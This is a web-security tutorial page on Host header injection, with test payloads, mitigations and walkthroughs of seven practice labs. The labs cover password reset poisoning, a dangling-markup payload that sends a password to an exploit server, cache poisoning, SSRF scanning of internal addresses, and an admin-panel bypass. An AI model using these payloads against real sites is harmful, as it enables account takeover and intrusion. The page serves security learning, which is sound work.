[Home](../README.md) / [Web security](README.md) / HTTP and caching

# Host header injection

| Reference | Details |
|---|---|
| **Summary** | The application trusts the `Host` header supplied by the client. |
| **Impact** | Password reset poisoning, cache poisoning and access to internal systems. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-644](https://cwe.mitre.org/data/definitions/644.html), [CWE-20](https://cwe.mitre.org/data/definitions/20.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Password reset emails, absolute links, virtual hosts, caches, routing |
| **Tools** | Burp Suite, Collaborator |
| **Remediation** | Define the domain in the server configuration and reject unknown `Host` values. |
| **Practice** | 7 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Test cases](#test-cases) · [Labs](#labs) · [Mitigation](#mitigation)

## Description

The `Host` header tells a server which website the browser wants. Problems start when the app trusts it without checking.

Some proxies choose the destination from this header, so a change may send the request elsewhere. Burp keeps the target and the header separate, which makes testing possible.

## Impact

1. Web cache poisoning
2. Password reset poisoning
3. Access to other sites on the same server
4. Bypassed security controls
5. Open redirects or injected content
6. Business logic flaws
7. Server-side flaws such as SQL injection

## Test cases

### Changed values

```http
Host: vulnerable-website.com:bad-stuff-here
Host: notvulnerable-website.com
Host: hacked-subdomain.vulnerable-website.com
```

### Two Host headers

```http
GET /example HTTP/1.1
Host: vulnerable-website.com
Host: bad-stuff-here
```

### Full address in the request line

```http
GET https://vulnerable-website.com/ HTTP/1.1
Host: bad-stuff-here
```

### An indented header

```http
GET /example HTTP/1.1
    Host: bad-stuff-here
Host: vulnerable-website.com
```

### Other headers

Proxies use extra headers to pass on the original host. Try these:

- `X-Forwarded-Host`
- `X-Host`
- `X-Forwarded-Server`
- `X-HTTP-Host-Override`
- `Forwarded`

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Basic password reset poisoning</b></summary>

**Goal:** Log in as `carlos`.

**Method:** The reset link is built from the `Host` header, so the token is sent to the attacker's domain.

**Steps**

1. Send `POST /forgot-password` to Repeater.
2. Change `Host` to your exploit server and the username to `carlos`.
3. Send it and copy the token from the exploit server's log.
4. Open your own reset link, replace the token and set a new password.
5. Log in as `carlos`.

If `Host` is protected, try `X-Forwarded-Host`, as on the [Authentication](04-authentication.md) page.

</details>

<details>
<summary><b>Lab 2: Password reset poisoning with dangling markup</b></summary>

**Goal:** Log in as `carlos`.

**Method:** The email contains the new password. Dangling markup in the header captures it.

**Steps**

1. Add a port to the `Host` header, such as `:80`. The site accepts any text there.
2. View the raw email. Your text appears inside a link.
3. Change the username to `carlos` and break out of the link:

```http
Host: YOUR-LAB-ID.web-security-academy.net:'<a href="//YOUR-EXPLOIT-SERVER.exploit-server.net/?
```

4. Open the log. The text after `/?` contains the new password.
5. Log in as `carlos`.

</details>

<details>
<summary><b>Lab 3: Web cache poisoning via an ambiguous request</b></summary>

**Goal:** Show the cookie of everyone who opens the home page.

**Method:** The cache uses the first `Host` header, but the application uses the second for a script URL.

**Steps**

1. Add `?cb=123` to the request, so you don't affect others while testing.
2. Add a second `Host` header. Its value appears in the address of `/resources/js/tracking.js`.
3. On the exploit server, create `/resources/js/tracking.js` with `alert(document.cookie)`.
4. Put the exploit server's name in the second header.
5. Remove `?cb=123` and send the request until it is cached.

</details>

<details>
<summary><b>Lab 4: Host header authentication bypass</b></summary>

**Goal:** Delete `carlos`.

**Method:** Access to the administration panel depends on the `Host` header.

**Steps**

1. Open `/admin`. It says that only local users have access.
2. Change `Host` to `localhost`. The panel opens.
3. Send `GET /admin/delete?username=carlos` with the same header.

</details>

<details>
<summary><b>Lab 5: Routing-based SSRF</b></summary>

**Goal:** Reach an internal admin panel and delete `carlos`.

**Method:** The front-end server routes the request to the address in the `Host` header.

**Steps**

1. Put your Collaborator address in `Host`. A request arrives, so the server follows it.
2. In Intruder, turn off **Update Host header to match target**.
3. Set `Host` to `192.168.0.§0§` and test 0 to 255. A `302` reply shows the admin panel.
4. Open `/admin` with that address. Copy the CSRF token and the new session cookie.
5. Delete the user:

```text
GET /admin/delete?csrf=YOUR-TOKEN&username=carlos
```

</details>

<details>
<summary><b>Lab 6: SSRF through flawed request parsing</b></summary>

**Goal:** The same as in the previous lab.

**Method:** The `Host` header is not validated when the request line contains an absolute URL.

**Steps**

1. Write the request line with the full lab address:

```http
GET https://YOUR-LAB-ID.web-security-academy.net/ HTTP/1.1
Host: YOUR-COLLABORATOR
```

2. Poll **Collaborator**. The changed `Host` is used.
3. Continue as in the previous lab, keeping the full address in the request line.

</details>

<details>
<summary><b>Lab 7: Connection state attack</b></summary>

**Goal:** Reach the admin panel at `192.168.0.1` and delete `carlos`.

**Method:** Only the first request on a connection is validated.

**Steps**

1. Make two tabs: a normal `GET /` request, and `GET /admin` with `Host: 192.168.0.1`.
2. Put them in a group and set `Connection: keep-alive`.
3. Choose **Send group in sequence (single connection)**.
4. The second reply is the admin panel. Copy the CSRF token.
5. Change the second request to a `POST` to `/admin/delete` with the token and `username=carlos`. Send the group again.

</details>

## Mitigation

- Set the site's own domain in the configuration instead of reading it from the header.
- If you must read it, compare it with a list of allowed domains.
- Don't support extra headers such as `X-Forwarded-Host` unless you need them.
- Configure the load balancer to forward requests only to known addresses.
- Don't host internal sites on the same server as public ones.

---

Previous: [Buffer overflow](34-buffer-overflow.md) | Next: [HTTP request smuggling](36-request-smuggling.md)
